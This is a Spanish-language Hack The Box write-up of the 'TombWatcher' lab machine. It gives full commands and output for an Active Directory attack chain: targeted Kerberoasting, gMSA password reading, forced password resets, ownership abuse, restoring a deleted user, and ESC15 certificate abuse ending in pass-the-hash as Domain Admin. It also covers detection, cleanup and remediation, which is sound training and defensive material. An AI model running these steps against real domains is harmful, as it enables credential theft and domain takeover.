---
title: "HTB — TombWatcher"
date: 2026-12-15 16:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, ad, kerberos, bloodhound, kerberoasting, gmsa, acl, bloodyad, ad-recycle-bin, adcs, esc15, certipy, privesc]
logo: logo.png
image:
  path: banner.png
  alt: "TombWatcher — Hack The Box"
description: "Assumed breach en Active Directory: una cadena de ACLs (WriteSPN, AddSelf, ReadGMSAPassword, ForceChangePassword, WriteOwner), un usuario rescatado de la papelera de AD y ESC15 en AD CS hasta Domain Admin."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows (controlador de dominio) |
| Dificultad | Media |
| IP | `<IP_TOMBWATCHER>` |
| Dominio | `tombwatcher.htb` (DC: `DC01`) |
| Técnicas | Assumed breach · BloodHound · Targeted Kerberoast (WriteSPN) · AddSelf · ReadGMSAPassword · ForceChangePassword · WriteOwner · GenericAll sobre una OU · Papelera de reciclaje de AD · AD CS ESC15 (CVE-2024-49019) · Pass-the-hash |

La máquina empieza con credenciales de un usuario de dominio, `henry`, como en un pentest interno de tipo *assumed breach*. No hay ninguna vulnerabilidad de software hasta el final: todo es una cadena de permisos mal asignados que BloodHound dibuja casi entera. `henry` puede escribir el SPN de `alfred` (Kerberoast dirigido), `alfred` puede meterse en el grupo `Infrastructure`, ese grupo lee la contraseña de la gMSA `ansible_dev$`, que puede resetear la de `sam`, que es capaz de adueñarse de `john`. `john` entra por WinRM y tiene `GenericAll` sobre la OU `ADCS`, donde vivía un usuario `cert_admin` que fue borrado. Lo restauramos desde la papelera de AD y resulta que puede enrolarse en una plantilla de certificado vulnerable a ESC15, con lo que pedimos un certificado en nombre de `Administrator`.

> [!note] Cadena de ataque
> `henry` → WriteSPN → Kerberoast de `alfred` → AddSelf a `Infrastructure` → ReadGMSAPassword de `ansible_dev$` → ForceChangePassword sobre `sam` → WriteOwner sobre `john` → WinRM (user) → GenericAll sobre la OU `ADCS` → restaurar `cert_admin` → ESC15 → certificado de `Administrator` → hash NT → Domain Admin.

## Reconocimiento

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_TOMBWATCHER>
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,5985,9389 -oN services.txt <IP_TOMBWATCHER>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 53/tcp | DNS | Simple DNS Plus |
| 80/tcp | HTTP | IIS 10.0, página por defecto |
| 88/tcp, 464/tcp | Kerberos / kpasswd | Es un controlador de dominio |
| 135, 593/tcp | MSRPC / RPC over HTTP | |
| 139, 445/tcp | SMB | Firma requerida |
| 389, 636, 3268/tcp | LDAP / LDAPS / Global Catalog | Dominio `tombwatcher.htb`, host `DC01` |
| 5985/tcp | WinRM | Para más adelante |
| 9389/tcp | AD Web Services | Lo usa el módulo de PowerShell de AD |

La combinación 53 + 88 + 389 + 445 + 3268 + 9389 es la firma de un DC. El certificado de LDAPS da el nombre del host y del dominio:

```bash
echo '<IP_TOMBWATCHER> tombwatcher.htb dc01.tombwatcher.htb DC01' | sudo tee -a /etc/hosts
```

### El reloj va cuatro horas adelantado

Los scripts de nmap muestran un `clock-skew` de unas **+4 horas**. Kerberos tolera como mucho 5 minutos de diferencia, así que cualquier cosa que pida tickets (Kerberoast, certipy, `-k`) falla con `KRB_AP_ERR_SKEW` hasta que sincronizamos con el DC:

```bash
sudo timedatectl set-ntp off      # para que el sistema no lo vuelva a corregir
sudo ntpdate <IP_TOMBWATCHER>
```

> [!tip] Sincronizar primero
> En cualquier máquina de AD, mirar el `clock-skew` de nmap y sincronizar antes de tocar Kerberos. Si no se puede cambiar la hora del sistema, `faketime` hace lo mismo por comando.

## Punto de partida: henry

HTB nos da las credenciales de `henry` (`<PASS_HENRY>`). Lo primero es ver qué puede hacer:

```bash
nxc smb <IP_TOMBWATCHER> -u henry -p '<PASS_HENRY>'          # [+] válido
nxc winrm <IP_TOMBWATCHER> -u henry -p '<PASS_HENRY>'        # sin acceso
nxc smb <IP_TOMBWATCHER> -u henry -p '<PASS_HENRY>' --shares # solo los recursos por defecto
```

Credenciales válidas en SMB, sin WinRM y sin recursos interesantes. Con un usuario de dominio y nada más, lo que toca es enumerar AD entero.

### BloodHound

```bash
bloodhound-python -u henry -p '<PASS_HENRY>' -d tombwatcher.htb -ns <IP_TOMBWATCHER> -c All --zip
```

Tras cargar el zip, marcar a `henry` como *Owned* y mirar **Outbound Object Control**. A partir de ahí la cadena se sigue nodo a nodo:

| Desde | Permiso | Hacia |
| --- | --- | --- |
| `henry` | WriteSPN | `alfred` |
| `alfred` | AddSelf | grupo `Infrastructure` |
| `Infrastructure` | ReadGMSAPassword | `ansible_dev$` |
| `ansible_dev$` | ForceChangePassword | `sam` |
| `sam` | WriteOwner | `john` |
| `john` | GenericAll | OU `ADCS` |

> [!tip] Think dumber
> En un assumed breach, la respuesta suele estar en "qué puede hacer este usuario sobre otros objetos". Volver a BloodHound cada vez que se compromete un usuario nuevo y marcarlo como *Owned*.

## henry → alfred: Targeted Kerberoast

`WriteSPN` permite poner un `servicePrincipalName` a `alfred`. Una cuenta con SPN es kerberoastable: cualquier usuario del dominio puede pedir un TGS para ese servicio, cifrado con la clave derivada de la contraseña de `alfred`, y crackearlo offline. `targetedKerberoast.py` hace todo el ciclo (añadir SPN, pedir el ticket y quitar el SPN):

```bash
python3 targetedKerberoast.py -v -d tombwatcher.htb -u henry -p '<PASS_HENRY>' --dc-ip <IP_TOMBWATCHER>
# [+] Printing hash for (Alfred)
# $krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb/Alfred*$<HASH_TGS_ALFRED>
```

```bash
hashcat -m 13100 alfred.hash /usr/share/wordlists/rockyou.txt
# → <PASS_ALFRED>
```

Si el script da `KRB_AP_ERR_SKEW`, es el reloj: volver a la sección anterior.

## alfred → Infrastructure → ansible_dev$

`AddSelf` sobre `Infrastructure` significa que `alfred` puede añadirse a sí mismo al grupo:

```bash
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u alfred -p '<PASS_ALFRED>' add groupMember Infrastructure alfred
# [+] alfred added to Infrastructure
```

Los miembros de `Infrastructure` pueden leer `msDS-ManagedPassword` de la *Group Managed Service Account* `ansible_dev$`. De ese blob se saca directamente el hash NT de la cuenta:

```bash
python3 gMSADumper.py -u alfred -p '<PASS_ALFRED>' -d tombwatcher.htb
# ansible_dev$:::<NT_HASH_ANSIBLE_DEV>

# Alternativa con NetExec
nxc ldap <IP_TOMBWATCHER> -u alfred -p '<PASS_ALFRED>' --gmsa
```

> [!note] gMSA
> Las gMSA tienen contraseñas largas y aleatorias que rota el DC, así que no se crackean: se usa el hash NT tal cual (pass-the-hash). La protección real es quién está en `PrincipalsAllowedToRetrieveManagedPassword`.

## ansible_dev$ → sam: ForceChangePassword

`ForceChangePassword` es un reset sin conocer la contraseña actual. bloodyAD acepta el hash NT con `-p :<hash>`:

```bash
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u 'ansible_dev$' -p ':<NT_HASH_ANSIBLE_DEV>' set password sam '<NEW_PASS_SAM>'
# [+] Password changed successfully!
```

En un pentest real, resetear la contraseña de un usuario rompe su sesión y se nota. Hay que acordarlo con el cliente y anotarlo para la limpieza.

## sam → john: WriteOwner

`WriteOwner` permite hacerse dueño del objeto `john`. El dueño de un objeto puede modificar su DACL, así que el camino tiene tres pasos: hacerse dueño, darse `GenericAll` y resetear la contraseña.

```bash
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u sam -p '<NEW_PASS_SAM>' set owner john sam
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u sam -p '<NEW_PASS_SAM>' add genericAll john sam
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u sam -p '<NEW_PASS_SAM>' set password john '<NEW_PASS_JOHN>'
```

Lo mismo con impacket, para quien lo tenga instalado:

```bash
owneredit.py -action write -new-owner sam -target john 'tombwatcher.htb/sam:<NEW_PASS_SAM>'
dacledit.py -action write -rights FullControl -principal sam -target john 'tombwatcher.htb/sam:<NEW_PASS_SAM>'
net rpc password john '<NEW_PASS_JOHN>' -U 'tombwatcher.htb/sam%<NEW_PASS_SAM>' -S <IP_TOMBWATCHER>
```

`john` está en `Remote Management Users`:

```bash
evil-winrm -i <IP_TOMBWATCHER> -u john -p '<NEW_PASS_JOHN>'
```

La flag de usuario está en el escritorio de `john`.

## Escalada: de john a Domain Admin

### GenericAll sobre una OU vacía

BloodHound muestra que `john` tiene `GenericAll` sobre la OU `ADCS`. Ese permiso se hereda a los objetos que haya dentro, pero la OU está vacía. El nombre sugiere certificados, y `certipy find` con los usuarios que ya tenemos no encuentra nada explotable. ¿Qué había en esa OU?

### La papelera de AD

Si la *AD Recycle Bin* está activada, los objetos borrados se conservan con todos sus atributos durante un tiempo, y `lastKnownParent` dice dónde estaban:

```powershell
Get-ADObject -Filter 'isDeleted -eq $true -and objectClass -eq "user"' -IncludeDeletedObjects -Properties samAccountName,lastKnownParent,whenChanged,objectSid |
  Select-Object samAccountName,lastKnownParent,whenChanged,ObjectGUID
```

Aparecen **tres** objetos `cert_admin` borrados, todos con `lastKnownParent` = `OU=ADCS,DC=tombwatcher,DC=htb` y distinto `ObjectGUID`. Restauramos el más reciente por su GUID; al volver a la OU `ADCS` hereda el `GenericAll` de `john`, así que podemos resetearle la contraseña y habilitarlo:

```powershell
Restore-ADObject -Identity <GUID_CERT_ADMIN>
Set-ADAccountPassword -Identity cert_admin -Reset -NewPassword (ConvertTo-SecureString '<NEW_PASS_CERT_ADMIN>' -AsPlainText -Force)
Enable-ADAccount -Identity cert_admin
```

> [!tip] Objetos borrados
> Un permiso sobre un contenedor vacío es una pista. Comprobar siempre la papelera de AD (`-IncludeDeletedObjects`): un usuario borrado conserva sus permisos y sus pertenencias a plantillas, grupos, etc. cuando se restaura.

### certipy: plantilla WebServer y ESC15

Con `cert_admin`, certipy sí encuentra algo:

```bash
certipy find -u cert_admin -p '<NEW_PASS_CERT_ADMIN>' -dc-ip <IP_TOMBWATCHER> -vulnerable -enabled -stdout
```

```text
Certificate Authorities
  CA Name                             : tombwatcher-CA-1
Certificate Templates
  Template Name                       : WebServer
  Enrollee Supplies Subject           : True
  Schema Version                      : 1
  Extended Key Usage                  : Server Authentication
  Permissions
    Enrollment Rights                 : TOMBWATCHER.HTB\cert_admin
  [!] Vulnerabilities
    ESC15                             : Enrollee supplies subject and schema version is 1.
```

**ESC15** (CVE-2024-49019, "EKUwu"): en las plantillas de esquema **v1** la CA acepta las *Application Policies* que mete el solicitante en la petición, aunque la plantilla solo diga *Server Authentication*. Hay dos formas de explotarlo: pedir un certificado con la política *Client Authentication* y un UPN arbitrario (autenticación vía Schannel/LDAPS), o pedirlo con la política **Certificate Request Agent** para convertirse en agente de inscripción y luego pedir certificados en nombre de otros (como ESC3). Aquí usamos la segunda, que termina con PKINIT y el hash NT.

### Paso 1: certificado de agente de inscripción

```bash
certipy req -u cert_admin -p '<NEW_PASS_CERT_ADMIN>' -dc-ip <IP_TOMBWATCHER> \
  -target dc01.tombwatcher.htb -ca tombwatcher-CA-1 -template WebServer \
  -application-policies 'Certificate Request Agent'
# [*] Saving certificate and private key to 'cert_admin.pfx'
```

### Paso 2: certificado de Administrator en su nombre

Con ese certificado firmamos una petición *on-behalf-of* contra la plantilla `User`, que sí permite autenticación de cliente:

```bash
certipy req -u cert_admin -p '<NEW_PASS_CERT_ADMIN>' -dc-ip <IP_TOMBWATCHER> \
  -target dc01.tombwatcher.htb -ca tombwatcher-CA-1 -template User \
  -pfx cert_admin.pfx -on-behalf-of 'tombwatcher\Administrator'
# [*] Saving certificate and private key to 'administrator.pfx'
```

### Paso 3: PKINIT y hash NT

```bash
certipy auth -pfx administrator.pfx -dc-ip <IP_TOMBWATCHER> -domain tombwatcher.htb
# [*] SAN UPN: 'Administrator@tombwatcher.htb'
# [*] Got TGT
# [*] Got hash for 'administrator@tombwatcher.htb': aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>
```

`certipy auth` pide un TGT con el certificado (PKINIT) y luego usa UnPAC-the-hash para sacar el hash NT del PAC. Con él, pass-the-hash por WinRM:

```bash
evil-winrm -i <IP_TOMBWATCHER> -u Administrator -H <NT_HASH_ADMIN>
```

Somos Administrator del dominio. La flag de root está en el escritorio de `Administrator`.

## Limpieza

Esta máquina se resuelve casi sin subir ficheros, pero se cambian muchos objetos de AD. Todo debe quedar en el informe y deshacerse:

```bash
# Sacar a alfred de Infrastructure
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u Administrator -p ':<NT_HASH_ADMIN>' remove groupMember Infrastructure alfred

# Quitar el GenericAll que se dio sam sobre john (el dueño original se restaura desde PowerShell)
bloodyAD --host <IP_TOMBWATCHER> -d tombwatcher.htb -u Administrator -p ':<NT_HASH_ADMIN>' remove genericAll john sam
```

```powershell
# Como Administrator: comprobar que alfred no conserva SPN (targetedKerberoast lo quita solo)
Get-ADUser alfred -Properties servicePrincipalName

# Volver a deshabilitar/borrar cert_admin y revocar los certificados emitidos desde la consola de la CA
Disable-ADAccount cert_admin
```

- Las contraseñas de `sam`, `john` y `cert_admin` se cambiaron: el cliente debe restablecerlas (no se pueden devolver a las originales).
- Restaurar el dueño original de `john` (anotarlo **antes** de cambiarlo con `bloodyAD get object john --attr nTSecurityDescriptor`).
- Revocar en la CA los dos certificados emitidos (`cert_admin` con *Certificate Request Agent* y el de `Administrator`).
- En la máquina atacante: borrar `cert_admin.pfx`, `administrator.pfx`, `administrator.ccache`, `alfred.hash` y el zip de BloodHound.
- Volver a activar la sincronización horaria: `sudo timedatectl set-ntp on`.

> [!tip] En el informe
> Para un assumed breach de AD, la limpieza es una tabla: objeto, atributo cambiado, valor anterior, valor nuevo, hora. Los certificados emitidos siguen siendo válidos después de cambiar contraseñas, así que revocarlos es parte de la remediación, no un detalle.

## Lecciones aprendidas

- **Sincronizar la hora con el DC antes de nada.** Un `clock-skew` de horas rompe todo lo que use Kerberos.
- **BloodHound después de cada usuario nuevo.** La cadena de esta máquina tiene seis saltos y cada uno se ve desde el anterior marcándolo como *Owned*.
- **WriteSPN = Kerberoast dirigido.** `targetedKerberoast.py` pone el SPN, saca el hash y lo quita.
- **Las gMSA no se crackean:** se lee `msDS-ManagedPassword` y se usa el hash NT directamente.
- **WriteOwner → dueño → GenericAll → lo que haga falta.** Ser dueño de un objeto equivale a poder reescribir su DACL.
- **bloodyAD cubre casi todo lo de impacket para ACLs** (`add groupMember`, `set password`, `set owner`, `add genericAll`) y acepta hashes con `-p :<hash>`.
- **Un permiso sobre algo vacío es una pista.** Mirar la papelera de AD: los objetos borrados vuelven con sus permisos.
- **Repetir `certipy find` con cada usuario nuevo.** Los permisos de inscripción dependen de quién pregunta: con `henry` o `john` no salía nada.
- **ESC15 afecta a plantillas v1 con "supplies subject".** La vía *Certificate Request Agent* + `-on-behalf-of` termina en PKINIT y hash NT.

## Cadena de ataque

```text
nmap → DC (53, 88, 389, 445, 3268, 5985, 9389) → tombwatcher.htb / DC01
  → clock-skew +4 h → ntpdate contra el DC
  → henry (credenciales dadas): SMB sí, WinRM no
  → bloodhound-python -c All
  → henry WriteSPN alfred → targetedKerberoast.py → hashcat -m 13100 → <PASS_ALFRED>
  → alfred AddSelf Infrastructure → bloodyAD add groupMember
  → Infrastructure ReadGMSAPassword ansible_dev$ → gMSADumper → <NT_HASH_ANSIBLE_DEV>
  → ansible_dev$ ForceChangePassword sam → bloodyAD set password
  → sam WriteOwner john → set owner + add genericAll + set password
  → evil-winrm como john (user)
  → john GenericAll OU=ADCS (vacía) → Get-ADObject -IncludeDeletedObjects → 3 × cert_admin
  → Restore-ADObject (el más reciente) + reset de contraseña + Enable-ADAccount
  → certipy find -vulnerable → WebServer (v1, supplies subject) → ESC15
  → certipy req -application-policies 'Certificate Request Agent' → cert_admin.pfx
  → certipy req -template User -on-behalf-of Administrator → administrator.pfx
  → certipy auth → <NT_HASH_ADMIN> → evil-winrm -H → Domain Admin
```

## Visión defensiva

- **Detección:** cambios en `servicePrincipalName` de cuentas de usuario seguidos de una petición de TGS con RC4 para ese SPN (eventos 5136 y 4769 con cifrado 0x17); altas en grupos privilegiados o con permisos delegados (4728/4732/4756); lecturas de `msDS-ManagedPassword` desde equipos que no son los servidores previstos; resets de contraseña hechos por cuentas de servicio (4724); cambios de dueño o de DACL en objetos de usuario (5136 sobre `nTSecurityDescriptor`); restauraciones desde la papelera de AD (5136/5138); peticiones de certificado con *Application Policies* añadidas por el solicitante o con *on-behalf-of* (eventos 4886/4887 de la CA); logons PKINIT (4768 con tipo de preautenticación 16) de cuentas que normalmente usan contraseña.
- **Mitigación:** auditar las ACL de AD de forma periódica (BloodHound/PingCastle desde el lado defensivo); limitar quién puede leer las contraseñas de las gMSA; no delegar `ForceChangePassword`, `WriteOwner` ni `GenericAll` a cuentas de servicio o usuarios normales; revisar qué se borra y qué permisos quedan sobre OUs vacías; aplicar el parche de noviembre de 2024 para CVE-2024-49019 y retirar o duplicar a esquema v2+ las plantillas v1 con *Enrollee Supplies Subject*; exigir aprobación del gestor de la CA para plantillas sensibles.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| `henry` tiene WriteSPN sobre `alfred` | Alto | Quitar el permiso; contraseñas largas (25+ caracteres) para cualquier cuenta con SPN; forzar AES y deshabilitar RC4 en Kerberos |
| Contraseña de `alfred` crackeable con rockyou | Alto | Política de contraseñas robusta y comprobación contra listas de contraseñas filtradas |
| `alfred` puede añadirse a `Infrastructure` (AddSelf) | Alto | Retirar el *Self-Membership*; la pertenencia a grupos con permisos delegados la gestiona solo un administrador |
| `Infrastructure` puede leer la contraseña de `ansible_dev$` | Alto | Limitar `PrincipalsAllowedToRetrieveManagedPassword` a los equipos que usan la gMSA, no a grupos de usuarios |
| `ansible_dev$` puede resetear la contraseña de `sam` (ForceChangePassword) | Alto | Quitar el permiso; una cuenta de servicio no necesita resetear contraseñas de usuarios |
| `sam` tiene WriteOwner sobre `john` | Alto | Quitar el permiso y fijar como dueño a *Domain Admins*; revisar todos los ACE de tipo WriteOwner/WriteDACL |
| `john` tiene GenericAll sobre la OU `ADCS` | Alto | Reducir a los permisos concretos que necesite; un GenericAll heredable sobre una OU alcanza a todo lo que se cree o restaure dentro |
| Usuarios borrados en la papelera con permisos sobre AD CS | Medio | Al dar de baja una cuenta, retirar antes sus permisos en plantillas y CA; revisar periódicamente la papelera de AD |
| Plantilla `WebServer` vulnerable a ESC15 (CVE-2024-49019) | Crítico | Aplicar el parche; duplicar la plantilla a esquema v2+ o desactivar *Enrollee Supplies Subject*; restringir la inscripción a los equipos que la necesitan; activar aprobación del gestor |
| Pass-the-hash de `Administrator` por WinRM | Alto | Añadir las cuentas privilegiadas a *Protected Users*, usar LAPS y un modelo de niveles (tiering) para administradores |

## Referencias

- [TombWatcher — Hack The Box](https://app.hackthebox.com/machines/TombWatcher)
- [targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [gMSADumper](https://github.com/micahvandeusen/gMSADumper)
- [Certipy](https://github.com/ly4k/Certipy)
- [EKUwu: Not just another AD CS ESC — TrustedSec](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [CVE-2024-49019 — Microsoft](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2024-49019)
- [AD Recycle Bin — Microsoft Learn](https://learn.microsoft.com/windows-server/identity/ad-ds/get-started/adac/introduction-to-active-directory-administrative-center-enhancements--level-100-#ad_recycle_bin_mgmt)
